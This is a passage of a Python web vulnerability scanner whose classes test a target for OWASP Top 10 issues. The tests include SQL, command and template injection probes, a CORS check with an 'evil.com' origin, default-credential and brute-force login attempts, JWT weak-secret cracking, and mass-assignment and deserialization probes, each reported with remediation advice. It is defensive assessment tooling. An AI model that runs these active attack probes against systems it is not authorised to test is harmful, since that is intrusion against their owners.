            qs = urllib.parse.parse_qs(parsed.query)
            if qs:
                for param in qs:
                    endpoints.append({
                        "url": full, "method": "GET",
                        "params": {k: v[0] for k, v in qs.items()},
                        "target_param": param,
                    })
        return endpoints

    # ── SQL Injection ─────────────────────────────────────────────────────────
    def _test_sqli(self, ep: dict):
        url     = ep["url"]
        method  = ep["method"]
        params  = dict(ep["params"])
        param   = ep["target_param"]
        orig_val = params.get(param, "")

        # Baseline
        baseline = self._do_request(url, method, params)
        if baseline is None:
            return
        baseline_len = len(baseline.text)

        for payload in SQLI_PAYLOADS:
            test_params = dict(params)
            test_params[param] = payload

            if "SLEEP" in payload or "WAITFOR" in payload or "pg_sleep" in payload:
                resp, elapsed = (
                    self.http.timed_get(url, params=test_params)
                    if method == "GET" else
                    self.http.timed_post(url, data=test_params)
                )
                if elapsed >= 3 and resp:
                    self.add(
                        owasp_code="A03", category="Injection",
                        severity="CRITICAL", cwe="CWE-89",
                        title="SQL Injection — Time-Based Blind",
                        description=f"Parameter '{param}' caused {elapsed:.1f}s delay.",
                        url=url, parameter=param, payload=payload,
                        evidence=f"Response delay: {elapsed:.1f}s",
                        remediation="Use parameterized queries / prepared statements.",
                    )
                    return
            else:
                resp = self._do_request(url, method, test_params)
                if resp is None:
                    continue

                # Error-based
                for sig in SQLI_ERROR_SIGNATURES:
                    if re.search(sig, resp.text, re.IGNORECASE):
                        self.add(
                            owasp_code="A03", category="Injection",
                            severity="CRITICAL", cwe="CWE-89",
                            title="SQL Injection — Error-Based",
                            description=f"SQL error triggered in parameter '{param}'.",
                            url=url, parameter=param, payload=payload,
                            evidence=re.search(sig, resp.text, re.IGNORECASE).group(0)[:200],
                            remediation="Use parameterized queries / prepared statements.",
                        )
                        return

                # Boolean-based (significant size difference)
                if payload in ("' AND 1=1--", "' AND 1=2--"):
                    diff = abs(len(resp.text) - baseline_len)
                    if diff > 100:
                        self.add(
                            owasp_code="A03", category="Injection",
                            severity="HIGH", cwe="CWE-89",
                            title="SQL Injection — Boolean-Based Blind",
                            description=f"Parameter '{param}' shows {diff}-byte difference with boolean payloads.",
                            url=url, parameter=param, payload=payload,
                            evidence=f"Baseline: {baseline_len}B, Modified: {len(resp.text)}B",
                            remediation="Use parameterized queries / prepared statements.",
                        )
                        return

    # ── XSS ──────────────────────────────────────────────────────────────────
    def _test_xss(self, ep: dict):
        url    = ep["url"]
        method = ep["method"]
        params = dict(ep["params"])
        param  = ep["target_param"]

        for payload in XSS_PAYLOADS[:6]:
            test_params = dict(params)
            test_params[param] = payload
            resp = self._do_request(url, method, test_params)
            if resp is None:
                continue
            # Check if payload is reflected without encoding
            if payload in resp.text and "Content-Security-Policy" not in resp.headers:
                self.add(
                    owasp_code="A03", category="Injection",
                    severity="HIGH", cwe="CWE-79",
                    title="Reflected XSS",
                    description=f"Unencoded payload reflected in parameter '{param}'.",
                    url=url, parameter=param, payload=payload,
                    evidence=f"Payload '{payload[:50]}' found verbatim in response.",
                    remediation="Output-encode all user input. Implement CSP.",
                )
                return
            # Template injection probe
            if payload in ("{{7*7}}", "${7*7}") and "49" in resp.text:
                self.add(
                    owasp_code="A03", category="Injection",
                    severity="CRITICAL", cwe="CWE-94",
                    title="Server-Side Template Injection (SSTI)",
                    description=f"Template expression evaluated in parameter '{param}'.",
                    url=url, parameter=param, payload=payload,
                    evidence="Expression {{7*7}} evaluated to 49",
                    remediation="Never render user input as templates. Use sandboxed engines.",
                )
                return

    # ── Command Injection ─────────────────────────────────────────────────────
    def _test_cmdi(self, ep: dict):
        url    = ep["url"]
        method = ep["method"]
        params = dict(ep["params"])
        param  = ep["target_param"]

        cmdi_indicators = ["root:", "uid=", "gid=", "daemon", "/bin/bash"]
        for payload in CMDI_PAYLOADS:
            test_params = dict(params)
            test_params[param] = payload
            resp, elapsed = (
                self.http.timed_get(url, params=test_params)
                if method == "GET" else
                self.http.timed_post(url, data=test_params)
            )
            if resp is None:
                continue
            if "sleep" in payload and elapsed >= 3:
                self.add(
                    owasp_code="A03", category="Injection",
                    severity="CRITICAL", cwe="CWE-78",
                    title="OS Command Injection — Time-Based",
                    description=f"Parameter '{param}' caused {elapsed:.1f}s delay via sleep.",
                    url=url, parameter=param, payload=payload,
                    evidence=f"Delay: {elapsed:.1f}s",
                    remediation="Never pass user input to shell. Use subprocess with args list.",
                )
                return
            for indicator in cmdi_indicators:
                if indicator in resp.text:
                    self.add(
                        owasp_code="A03", category="Injection",
                        severity="CRITICAL", cwe="CWE-78",
                        title="OS Command Injection",
                        description=f"Command output detected in response for parameter '{param}'.",
                        url=url, parameter=param, payload=payload,
                        evidence=resp.text[:200],
                        remediation="Never pass user input to shell. Use subprocess with args list.",
                    )
                    return

    def _do_request(self, url, method, params):
        if method == "GET":
            return self.http.get(url, params=params)
        return self.http.post(url, data=params)


# ══════════════════════════════════════════════════════════════════════════════
#  A04 — INSECURE DESIGN
# ══════════════════════════════════════════════════════════════════════════════

class A04_InsecureDesign(BaseModule):

    def run(self):
        Printer.section("A04", "Insecure Design")
        self._check_password_reset()
        self._check_rate_limiting()
        self._check_mass_assignment()
        self._check_debug_endpoints()

    def _check_password_reset(self):
        Printer.info("Testing password reset logic …")
        reset_paths = ["/reset-password", "/forgot-password", "/password/reset",
                       "/account/forgot", "/users/password/new", "/auth/reset"]
        for path in reset_paths:
            resp = self.http.get(self.url(path))
            if resp and resp.status_code == 200:
                # Check if reset is user-enumerable
                test_resp1 = self.http.post(self.url(path), data={"email": "doesnotexist@test.invalid"})
                test_resp2 = self.http.post(self.url(path), data={"email": "admin@" + urllib.parse.urlparse(self.target).netloc})
                if test_resp1 and test_resp2:
                    if len(test_resp1.text) != len(test_resp2.text):
                        self.add(
                            owasp_code="A04", category="Insecure Design",
                            severity="MEDIUM", cwe="CWE-640",
                            title="User Enumeration via Password Reset",
                            description="Different response for valid vs invalid email reveals user existence.",
                            url=self.url(path),
                            remediation="Return identical responses regardless of email validity.",
                        )
                break

    def _check_rate_limiting(self):
        Printer.info("Testing rate limiting on login …")
        login_paths = ["/login", "/signin", "/auth/login", "/user/login", "/api/login"]
        for path in login_paths:
            url = self.url(path)
            resp = self.http.get(url)
            if not resp or resp.status_code not in [200, 405]:
                continue
            # Fire 15 rapid requests
            status_codes = []
            for i in range(15):
                r = self.http.post(url, data={"username": "admin", "password": f"wrong{i}"})
                if r:
                    status_codes.append(r.status_code)
            rate_limited = any(c in [429, 403] for c in status_codes)
            locked = any("locked" in self.http.post(url, data={"username":"admin","password":"test"}).text.lower()
                         for _ in range(1) if self.http.post(url, data={"username":"admin","password":"test"}))
            if not rate_limited and not locked:
                self.add(
                    owasp_code="A04", category="Insecure Design",
                    severity="MEDIUM", cwe="CWE-307",
                    title="No Brute-Force / Rate Limiting on Login",
                    description="15 rapid login attempts succeeded without lockout or throttling.",
                    url=url,
                    remediation="Implement account lockout, CAPTCHA, or rate limiting (429).",
                )
            break

    def _check_mass_assignment(self):
        Printer.info("Testing for mass assignment vulnerability …")
        reg_paths = ["/register", "/signup", "/api/users", "/api/register", "/users/create"]
        priv_fields = {"role": "admin", "isAdmin": "true", "admin": "true", "is_superuser": "true"}
        for path in reg_paths:
            url = self.url(path)
            data = {"username": "testuser_" + str(int(time.time())),
                    "password": "Testpass1!", "email": "test@test.com"}
            data.update(priv_fields)
            resp = self.http.post(url, json_data=data)
            if resp and resp.status_code in [200, 201]:
                resp_data = resp.text.lower()
                if any(v in resp_data for v in ["admin", "superuser"]):
                    self.add(
                        owasp_code="A04", category="Insecure Design",
                        severity="HIGH", cwe="CWE-915",
                        title="Mass Assignment Vulnerability",
                        description="Privileged fields (role, isAdmin) accepted during user registration.",
                        url=url, payload=str(priv_fields),
                        remediation="Use allowlist DTOs. Never bind all request fields to model.",
                    )
                    break

    def _check_debug_endpoints(self):
        Printer.info("Checking debug / development endpoints …")
        debug_paths = [
            "/debug", "/console", "/actuator", "/actuator/env", "/actuator/health",
            "/actuator/mappings", "/actuator/beans", "/trace", "/env",
            "/_debug", "/phpinfo.php", "/.well-known/security.txt",
            "/api/debug", "/dev", "/status", "/health", "/metrics",
        ]
        for path in debug_paths:
            resp = self.http.get(self.url(path))
            if resp and resp.status_code == 200 and len(resp.text) > 100:
                sev = "HIGH" if "actuator" in path or "env" in path else "MEDIUM"
                self.add(
                    owasp_code="A04", category="Insecure Design",
                    severity=sev, cwe="CWE-489",
                    title=f"Debug / Development Endpoint Exposed: {path}",
                    description="Debug endpoint accessible in production environment.",
                    url=self.url(path),
                    evidence=f"HTTP 200 — {len(resp.text)} bytes",
                    remediation="Disable all debug/actuator endpoints in production.",
                )


# ══════════════════════════════════════════════════════════════════════════════
#  A05 — SECURITY MISCONFIGURATION
# ══════════════════════════════════════════════════════════════════════════════

class A05_SecurityMisconfiguration(BaseModule):

    def run(self):
        Printer.section("A05", "Security Misconfiguration")
        self._check_security_headers()
        self._check_sensitive_files()
        self._check_directory_listing()
        self._check_cors()
        self._check_info_disclosure()
        self._check_http_methods()

    def _check_security_headers(self):
        Printer.info("Checking HTTP security headers …")
        resp = self._base_resp()
        if not resp:
            return
        for header, description in SEC_HEADERS.items():
            if header not in resp.headers:
                sev = "MEDIUM" if header in ["Content-Security-Policy", "Strict-Transport-Security"] else "LOW"
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity=sev, cwe="CWE-16",
                    title=f"Missing Security Header: {header}",
                    description=description,
                    url=self.target,
                    remediation=f"Add '{header}' to all HTTP responses.",
                )

    def _check_sensitive_files(self):
        Printer.info(f"Probing {len(SENSITIVE_FILES)} sensitive paths …")
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as pool:
            future_map = {
                pool.submit(self.http.get, self.url(p)): p
                for p in SENSITIVE_FILES
            }
            for future in concurrent.futures.as_completed(future_map):
                path = future_map[future]
                resp = future.result()
                if resp is None or resp.status_code != 200:
                    continue
                text = resp.text.lower()
                # Only flag if it contains something interesting
                sensitive_keywords = [
                    "password", "secret", "key", "token", "db_", "database",
                    "user", "host", "root", "[boot", "git", "private",
                ]
                has_content = any(kw in text for kw in sensitive_keywords) or len(resp.text) > 50

                if has_content:
                    sev = "CRITICAL" if any(p in path for p in [".env", ".git", "id_rsa", "config"]) else "HIGH"
                    self.add(
                        owasp_code="A05", category="Security Misconfiguration",
                        severity=sev, cwe="CWE-538",
                        title=f"Sensitive File Exposed: {path}",
                        description=f"Sensitive file accessible at {path}.",
                        url=self.url(path),
                        evidence=resp.text[:200],
                        remediation="Block access to sensitive files via webserver config.",
                    )

    def _check_directory_listing(self):
        Printer.info("Checking directory listing …")
        dirs = ["/uploads/", "/files/", "/assets/", "/static/", "/images/",
                "/backup/", "/logs/", "/tmp/", "/data/"]
        for d in dirs:
            resp = self.http.get(self.url(d))
            if resp and resp.status_code == 200:
                if "Index of" in resp.text or "directory listing" in resp.text.lower():
                    self.add(
                        owasp_code="A05", category="Security Misconfiguration",
                        severity="MEDIUM", cwe="CWE-548",
                        title=f"Directory Listing Enabled: {d}",
                        description="Web server exposes directory contents.",
                        url=self.url(d),
                        remediation="Disable directory listing in webserver config (Options -Indexes).",
                    )

    def _check_cors(self):
        Printer.info("Testing CORS misconfiguration …")
        origins = [
            "https://evil.com",
            "null",
            "https://" + urllib.parse.urlparse(self.target).hostname + ".evil.com",
        ]
        for origin in origins:
            resp = self.http.session.get(
                self.target,
                headers={"Origin": origin},
                timeout=self.http.timeout
            )
            if not resp:
                continue
            acao = resp.headers.get("Access-Control-Allow-Origin", "")
            acac = resp.headers.get("Access-Control-Allow-Credentials", "")
            if acao in (origin, "*"):
                sev = "CRITICAL" if acac.lower() == "true" and acao != "*" else "HIGH"
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity=sev, cwe="CWE-942",
                    title=f"CORS Misconfiguration — Reflects Origin: {origin}",
                    description="Server reflects arbitrary Origin header in ACAO response.",
                    url=self.target, parameter="Origin: " + origin,
                    evidence=f"ACAO: {acao}, ACAC: {acac}",
                    remediation="Define explicit CORS allowlist. Never reflect Origin blindly.",
                )
                break

    def _check_info_disclosure(self):
        Printer.info("Checking server information disclosure …")
        resp = self._base_resp()
        if not resp:
            return
        for hdr in ["Server", "X-Powered-By", "X-AspNet-Version", "X-Generator", "X-Runtime"]:
            val = resp.headers.get(hdr)
            if val:
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity="LOW", cwe="CWE-200",
                    title=f"Server Information Disclosure: {hdr}",
                    description=f"Header reveals technology/version: {val}",
                    url=self.target,
                    evidence=f"{hdr}: {val}",
                    remediation=f"Remove or sanitize the '{hdr}' header.",
                )

    def _check_http_methods(self):
        Printer.info("Checking dangerous HTTP methods …")
        dangerous = ["TRACE", "DELETE", "PUT", "OPTIONS"]
        for method in dangerous:
            try:
                resp = self.http.session.request(method, self.target, timeout=5)
                if resp and resp.status_code in [200, 201, 204]:
                    self.add(
                        owasp_code="A05", category="Security Misconfiguration",
                        severity="MEDIUM", cwe="CWE-16",
                        title=f"Dangerous HTTP Method Enabled: {method}",
                        description=f"{method} method returned {resp.status_code}.",
                        url=self.target,
                        remediation=f"Disable {method} method in webserver configuration.",
                    )
            except Exception:
                pass


# ══════════════════════════════════════════════════════════════════════════════
#  A06 — VULNERABLE & OUTDATED COMPONENTS
# ══════════════════════════════════════════════════════════════════════════════

class A06_VulnerableComponents(BaseModule):

    KNOWN_VULN_VERSIONS = {
        "Apache/2.4.49": ("CVE-2021-41773", "Path Traversal / RCE", "CRITICAL"),
        "Apache/2.4.50": ("CVE-2021-42013", "Path Traversal / RCE", "CRITICAL"),
        "nginx/1.14":    ("CVE-2021-23017", "Off-by-one in resolver", "HIGH"),
        "PHP/5":         ("Multiple",       "PHP 5.x EOL — critical unpatched vulns", "HIGH"),
        "PHP/7.0":       ("Multiple",       "PHP 7.0 EOL", "MEDIUM"),
        "PHP/7.1":       ("Multiple",       "PHP 7.1 EOL", "MEDIUM"),
        "PHP/7.2":       ("Multiple",       "PHP 7.2 EOL", "MEDIUM"),
        "OpenSSL/1.0":   ("Multiple",       "OpenSSL 1.0 EOL", "HIGH"),
    }

    KNOWN_VULN_LIBS = {
        r'jquery[/\-](1\.[0-9]\.|2\.[0-2]\.)':      ("CVE-2019-11358", "jQuery prototype pollution", "MEDIUM"),
        r'jquery[/\-](1\.[0-9]\.)':                  ("CVE-2020-11022", "jQuery XSS", "HIGH"),
        r'angular[/\-](1\.[0-5]\.)':                 ("CVE-2019-14863", "AngularJS XSS", "HIGH"),
        r'bootstrap[/\-](2\.|3\.[0-3]\.)':           ("CVE-2018-14041", "Bootstrap XSS", "MEDIUM"),
        r'lodash[/\-](4\.[0-9]\.[0-9]|3\.)':        ("CVE-2021-23337", "Lodash command injection", "HIGH"),
        r'moment[/\-](2\.[1-9]\.|2\.[12][0-9]\.)':  ("CVE-2022-24785", "Moment.js path traversal", "HIGH"),
    }

    def run(self):
        Printer.section("A06", "Vulnerable & Outdated Components")
        self._check_server_versions()
        self._check_js_libraries()
        self._check_cms()

    def _check_server_versions(self):
        Printer.info("Detecting server technology versions …")
        resp = self._base_resp()
        if not resp:
            return
        server = resp.headers.get("Server", "") + resp.headers.get("X-Powered-By", "")

        for signature, (cve, desc, sev) in self.KNOWN_VULN_VERSIONS.items():
            if signature.lower() in server.lower():
                self.add(
                    owasp_code="A06", category="Vulnerable Components",
                    severity=sev, cwe="CWE-1104",
                    title=f"Vulnerable Component: {signature}",
                    description=f"{desc} — {cve}",
                    url=self.target, evidence=f"Server: {server}",
                    remediation="Update to latest stable version immediately.",
                )

    def _check_js_libraries(self):
        Printer.info("Scanning JavaScript libraries for known vulnerabilities …")
        resp = self._base_resp()
        if not resp:
            return
        soup = BeautifulSoup(resp.text, "html.parser")
        scripts_text = " ".join(
            s.get("src", "") for s in soup.find_all("script", src=True)
        )
        inline_text = " ".join(
            s.string or "" for s in soup.find_all("script") if not s.get("src") and s.string
        )
        combined = scripts_text + " " + resp.text[:10000]

        for pattern, (cve, desc, sev) in self.KNOWN_VULN_LIBS.items():
            m = re.search(pattern, combined, re.IGNORECASE)
            if m:
                self.add(
                    owasp_code="A06", category="Vulnerable Components",
                    severity=sev, cwe="CWE-1104",
                    title=f"Vulnerable JavaScript Library — {desc}",
                    description=f"{cve}: {desc}",
                    url=self.target, evidence=m.group(0),
                    remediation="Update to latest patched version.",
                )

    def _check_cms(self):
        Printer.info("Detecting CMS and checking version …")
        resp = self._base_resp()
        if not resp:
            return
        if "wp-content" in resp.text or "wp-includes" in resp.text:
            # WordPress
            ver_resp = self.http.get(self.url("/feed/"))
            ver_match = re.search(r'<generator>.*?WordPress[/ ]([\d.]+)', ver_resp.text if ver_resp else "")
            ver = ver_match.group(1) if ver_match else "Unknown"
            self.add(
                owasp_code="A06", category="Vulnerable Components",
                severity="INFO", cwe="CWE-1104",
                title=f"WordPress Detected (Version: {ver})",
                description="WordPress CMS identified. Verify version is patched.",
                url=self.target,
                remediation="Keep WordPress core, themes, and plugins updated.",
            )
        elif "joomla" in resp.text.lower():
            self.add(
                owasp_code="A06", category="Vulnerable Components",
                severity="INFO", cwe="CWE-1104",
                title="Joomla CMS Detected",
                description="Joomla CMS identified. Verify version is patched.",
                url=self.target,
                remediation="Keep Joomla core and extensions updated.",
            )


# ══════════════════════════════════════════════════════════════════════════════
#  A07 — IDENTIFICATION & AUTHENTICATION FAILURES
# ══════════════════════════════════════════════════════════════════════════════

class A07_AuthFailures(BaseModule):

    def run(self):
        Printer.section("A07", "Identification & Authentication Failures")
        self._check_default_credentials()
        self._check_jwt()
        self._check_session_fixation()
        self._check_weak_session_id()
        self._check_user_enumeration()

    def _check_default_credentials(self):
        Printer.info("Testing default credentials on login forms …")
        login_paths = ["/login", "/signin", "/admin/login", "/admin",
                       "/authenticate", "/user/login", "/auth/login", "/wp-login.php"]
        for path in login_paths:
            url = self.url(path)
            resp = self.http.get(url)
            if not resp or resp.status_code not in [200]:
                continue

            soup = BeautifulSoup(resp.text, "html.parser")
            form = soup.find("form")
            if not form:
                continue

            # Identify username/password field names
            user_field = pass_field = None
            for inp in form.find_all("input"):
                t = inp.get("type", "").lower()
                n = inp.get("name", "").lower()
                if t in ["text", "email"] or "user" in n or "email" in n or "login" in n:
                    user_field = inp.get("name")
                if t == "password" or "pass" in n:
                    pass_field = inp.get("name")

            if not user_field or not pass_field:
                continue

            for (user, passwd) in DEFAULT_CREDS:
                data = {user_field: user, pass_field: passwd}
                r = self.http.post(url, data=data)
                if not r:
                    continue
                success = (
                    r.status_code in [302, 301] or
                    any(kw in r.text.lower() for kw in ["dashboard", "logout", "welcome", "profile", "admin panel"])
                )
                if success:
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="CRITICAL", cwe="CWE-521",
                        title=f"Default Credentials Valid: {user}:{passwd}",
                        description="Default credentials allow authentication.",
                        url=url, payload=f"{user}:{passwd}",
                        remediation="Change all default credentials. Enforce strong password policy.",
                    )
                    return

    def _check_jwt(self):
        Printer.info("Analysing JWT tokens …")
        resp = self._base_resp()
        if not resp:
            return

        # Check cookies and Authorization header hints
        all_tokens = []
        for cookie in resp.cookies:
            if cookie.value.count(".") == 2:
                all_tokens.append(("Cookie: " + cookie.name, cookie.value))
        for hdr in ["Authorization", "X-Auth-Token"]:
            val = resp.headers.get(hdr, "")
            if val.startswith("Bearer ") and val.count(".") == 2:
                all_tokens.append((hdr, val.replace("Bearer ", "")))

        for (source, token) in all_tokens:
            try:
                parts = token.split(".")
                header_raw = base64.urlsafe_b64decode(parts[0] + "==")
                payload_raw = base64.urlsafe_b64decode(parts[1] + "==")
                header = json.loads(header_raw)
                payload = json.loads(payload_raw)

                self.add(
                    owasp_code="A07", category="Auth Failures",
                    severity="INFO", cwe="CWE-287",
                    title=f"JWT Token Found — {source}",
                    description="JWT present. Verifying algorithm and claims.",
                    evidence=f"alg={header.get('alg')}, payload keys={list(payload.keys())}",
                    url=self.target,
                    remediation="Verify JWT signature server-side. Reject 'none' algorithm.",
                )

                # Check for 'none' algorithm
                if header.get("alg", "").lower() in ["none", "null", ""]:
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="CRITICAL", cwe="CWE-347",
                        title="JWT Algorithm 'none' — Signature Bypass",
                        description="JWT header specifies 'none' algorithm — no signature needed.",
                        evidence=f"Header: {header}", url=self.target,
                        remediation="Reject JWTs with 'none' algorithm server-side.",
                    )

                # Weak secret detection
                weak_secrets = ["secret", "password", "123456", "key", "jwt", "token"]
                alg = header.get("alg", "HS256")
                if alg.startswith("HS"):
                    import hmac
                    sig_b64 = parts[2]
                    msg = f"{parts[0]}.{parts[1]}".encode()
                    for secret in weak_secrets:
                        import hashlib as _hashlib
                        expected = base64.urlsafe_b64encode(
                            hmac.new(secret.encode(), msg, _hashlib.sha256).digest()
                        ).rstrip(b"=")
                        if expected.decode() == sig_b64:
                            self.add(
                                owasp_code="A07", category="Auth Failures",
                                severity="CRITICAL", cwe="CWE-321",
                                title=f"JWT Signed with Weak Secret: '{secret}'",
                                description="JWT signature cracked with common secret.",
                                url=self.target,
                                remediation="Use a cryptographically strong random secret (256-bit).",
                            )
                            break

            except Exception:
                pass

    def _check_session_fixation(self):
        Printer.info("Testing session fixation …")
        pre_resp = self.http.get(self.target)
        if not pre_resp:
            return
        pre_cookies = {c.name: c.value for c in pre_resp.cookies}

        login_paths = ["/login", "/signin"]
        for path in login_paths:
            resp = self.http.post(self.url(path), data={"username": "test", "password": "test"})
            if resp:
                post_cookies = {c.name: c.value for c in resp.cookies}
                for name in pre_cookies:
                    if name in post_cookies and pre_cookies[name] == post_cookies[name]:
                        self.add(
                            owasp_code="A07", category="Auth Failures",
                            severity="HIGH", cwe="CWE-384",
                            title=f"Session Fixation — Cookie '{name}' Not Rotated After Login",
                            description="Session ID unchanged after authentication allows session fixation.",
                            url=self.url(path),
                            remediation="Regenerate session ID upon successful authentication.",
                        )
                        break

    def _check_weak_session_id(self):
        Printer.info("Analysing session ID entropy …")
        resp = self._base_resp()
        if not resp:
            return
        for cookie in resp.cookies:
            if any(kw in cookie.name.lower() for kw in ["sess", "token", "auth", "sid"]):
                val = cookie.value
                # Check length
                if len(val) < 16:
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="HIGH", cwe="CWE-330",
                        title=f"Short Session ID: '{cookie.name}' ({len(val)} chars)",
                        description="Session identifier is too short — low entropy.",
                        url=self.target, evidence=f"Cookie: {cookie.name}={val[:20]}…",
                        remediation="Use at least 128-bit (32 hex chars) random session IDs.",
                    )
                # Check if numeric only (sequential)
                if val.isdigit():
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="HIGH", cwe="CWE-330",
                        title=f"Predictable Session ID: '{cookie.name}' is numeric",
                        description="Session ID consists only of digits — likely sequential.",
                        url=self.target,
                        remediation="Use cryptographically random session IDs.",
                    )

    def _check_user_enumeration(self):
        Printer.info("Testing user enumeration …")
        login_paths = ["/login", "/signin"]
        for path in login_paths:
            url = self.url(path)
            r_valid   = self.http.post(url, data={"username": "admin", "password": "WRONG_PASSWORD_XYZ"})
            r_invalid = self.http.post(url, data={"username": "noexist_xyz_abc123", "password": "WRONG_PASSWORD_XYZ"})
            if r_valid and r_invalid:
                if len(r_valid.text) != len(r_invalid.text):
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="MEDIUM", cwe="CWE-203",
                        title="Username Enumeration via Login Response",
                        description="Different response sizes for valid vs invalid usernames.",
                        url=url,
                        evidence=f"Valid user resp: {len(r_valid.text)}B, Invalid: {len(r_invalid.text)}B",
                        remediation="Return identical responses for valid and invalid credentials.",
                    )
                    break


# ══════════════════════════════════════════════════════════════════════════════
#  A08 — SOFTWARE & DATA INTEGRITY FAILURES
# ══════════════════════════════════════════════════════════════════════════════

class A08_IntegrityFailures(BaseModule):

    def run(self):
        Printer.section("A08", "Software & Data Integrity Failures")
        self._check_deserialization()
        self._check_subresource_integrity()
        self._check_update_mechanism()

    def _check_deserialization(self):
        Printer.info("Testing for unsafe deserialization …")
        deser_paths = ["/upload", "/api/data", "/api/import", "/deserialize"]
        payloads = [
            b"rO0AB",            # Java serialized object prefix (base64)
            b"O:8:",             # PHP serialized object
            b"\xac\xed",        # Java serialization magic bytes
        ]
        for path in deser_paths:
            url = self.url(path)
            for payload in payloads:
                try:
                    resp = self.http.session.post(
                        url,
                        data=payload,
                        headers={"Content-Type": "application/x-java-serialized-object"},
                        timeout=5
                    )
                    if resp and any(
                        err in resp.text for err in
                        ["ClassNotFoundException", "ObjectInputStream", "java.io", "unserialize"]
                    ):
                        self.add(
                            owasp_code="A08", category="Integrity Failures",
                            severity="HIGH", cwe="CWE-502",
                            title="Potential Unsafe Deserialization",
                            description="Endpoint processes serialized objects and leaks errors.",
                            url=url, payload=payload.decode("latin-1", errors="replace")[:50],
                            remediation="Use JSON instead of serialization. Implement deserialization filters.",
                        )
                except Exception:
                    pass

    def _check_subresource_integrity(self):
        Printer.info("Checking Subresource Integrity (SRI) on external resources …")
        resp = self._base_resp()
        if not resp:
            return
        soup = BeautifulSoup(resp.text, "html.parser")
        for tag in soup.find_all(["script", "link"], src=True):
            src = tag.get("src") or tag.get("href", "")
            if src and ("cdn" in src or "ajax.googleapis" in src or src.startswith("http")):
                if not tag.get("integrity"):
                    self.add(
                        owasp_code="A08", category="Integrity Failures",
                        severity="LOW", cwe="CWE-353",
                        title="Missing Subresource Integrity (SRI)",
                        description=f"External resource loaded without integrity check: {src[:100]}",
                        url=self.target,
                        remediation="Add integrity and crossorigin attributes to external resources.",
                    )

    def _check_update_mechanism(self):
        Printer.info("Checking update/plugin fetch security …")
        resp = self._base_resp()
        if not resp:
            return
        # Detect insecure HTTP URLs in page that fetch resources
        http_resources = re.findall(r'src=["\'](http://[^"\']+)["\']', resp.text)
        for resource in http_resources[:5]:
            self.add(
                owasp_code="A08", category="Integrity Failures",
                severity="MEDIUM", cwe="CWE-319",
                title="Insecure HTTP Resource Loaded",
                description=f"Page loads resource over HTTP: {resource[:100]}",
                url=self.target,
                remediation="Use HTTPS for all resources. Enable CSP upgrade-insecure-requests.",
            )


# ══════════════════════════════════════════════════════════════════════════════
#  A09 — SECURITY LOGGING & MONITORING FAILURES
# ══════════════════════════════════════════════════════════════════════════════

class A09_LoggingFailures(BaseModule):

    def run(self):
        Printer.section("A09", "Security Logging & Monitoring Failures")
        self._check_error_exposure()
        self._check_stack_trace()
        self._check_log_files()

    def _check_error_exposure(self):
        Printer.info("Triggering error conditions to check log exposure …")
        error_triggers = [
            "/?id=AAAAAAAA-INVALID",
            "/nonexistent_path_xyz_12345",
            "/?__debug__=1",
            "/<script>",
        ]
        for suffix in error_triggers:
            try:
                resp = self.http.get(self.target + suffix)
                if not resp:
                    continue
                stack_patterns = [
                    r'Traceback \(most recent call last\)',
                    r'at .+\(.+\.java:\d+\)',
                    r'System\.Exception',
                    r'Stack trace:',
                    r'in .+\.php on line \d+',
                    r'Fatal error:',
                    r'Warning:.*on line',
                    r'mysqli_connect\(',
                    r'pg_connect\(',
                ]
                for pattern in stack_patterns:
                    if re.search(pattern, resp.text, re.IGNORECASE):
                        self.add(
                            owasp_code="A09", category="Logging Failures",
                            severity="MEDIUM", cwe="CWE-209",
                            title="Stack Trace / Debug Info in Error Response",
                            description="Application exposes internal errors to users.",
                            url=self.target + suffix,
                            evidence=re.search(pattern, resp.text, re.I).group(0)[:200],
                            remediation="Log errors server-side only. Show generic error pages to users.",
                        )
                        return
            except Exception:
                pass

    def _check_stack_trace(self):
        Printer.info("Testing stack trace in exception handling …")
        payloads = ["'", '{"broken":}', "null\x00byte", "%00"]
        test_paths = ["/api/", "/api/v1/", "/graphql"]
        for path in test_paths:
            for p in payloads:
                resp = self.http.get(self.url(path) + p)
                if resp and any(
                    kw in resp.text for kw in
                    ["NullPointerException", "UndefinedError", "TypeError:", "AttributeError"]
                ):
                    self.add(
                        owasp_code="A09", category="Logging Failures",
                        severity="LOW", cwe="CWE-209",
                        title="Unhandled Exception Returned to Client",
                        description="Application returns unhandled exception details in API response.",
                        url=self.url(path),
                        remediation="Implement global exception handlers returning generic error messages.",
                    )
                    return

    def _check_log_files(self):
        Printer.info("Checking for exposed log files …")
        log_paths = [
            "/logs/", "/log/", "/error.log", "/access.log",
            "/debug.log", "/application.log", "/logs/error.log",
            "/logs/access.log", "/var/log/apache2/error.log",
        ]
        for path in log_paths:
            resp = self.http.get(self.url(path))
            if resp and resp.status_code == 200 and len(resp.text) > 100:
                if any(kw in resp.text.lower() for kw in ["error", "warning", "exception", "get /"]):
                    self.add(
                        owasp_code="A09", category="Logging Failures",
                        severity="HIGH", cwe="CWE-532",
                        title=f"Log File Exposed: {path}",
                        description="Application log file accessible publicly.",
                        url=self.url(path),
                        evidence=resp.text[:200],
                        remediation="Move logs outside webroot or restrict access via webserver config.",
                    )


# ══════════════════════════════════════════════════════════════════════════════
#  A10 — SERVER-SIDE REQUEST FORGERY (SSRF)
# ══════════════════════════════════════════════════════════════════════════════

class A10_SSRF(BaseModule):

    SSRF_PARAM_NAMES = [
        "url", "uri", "link", "src", "source", "target",
        "redirect", "next", "dest", "destination", "redir",
        "page", "feed", "host", "endpoint", "callback",
        "continue", "return", "returnUrl", "goto", "fetch",
        "proxy", "remote", "image", "img", "load", "resource",
    ]

    def run(self):
        Printer.section("A10", "Server-Side Request Forgery (SSRF)")
        self._check_url_params()
        self._check_open_redirect()
        self._check_webhook_endpoints()

    def _find_url_params(self) -> list:
        """Find URL parameters that accept URLs."""
        resp = self._base_resp()
        endpoints = []
        if not resp:
            return endpoints
        soup = BeautifulSoup(resp.text, "html.parser")

        for a in soup.find_all("a", href=True):
            full = urllib.parse.urljoin(self.target, a["href"])
            parsed = urllib.parse.urlparse(full)
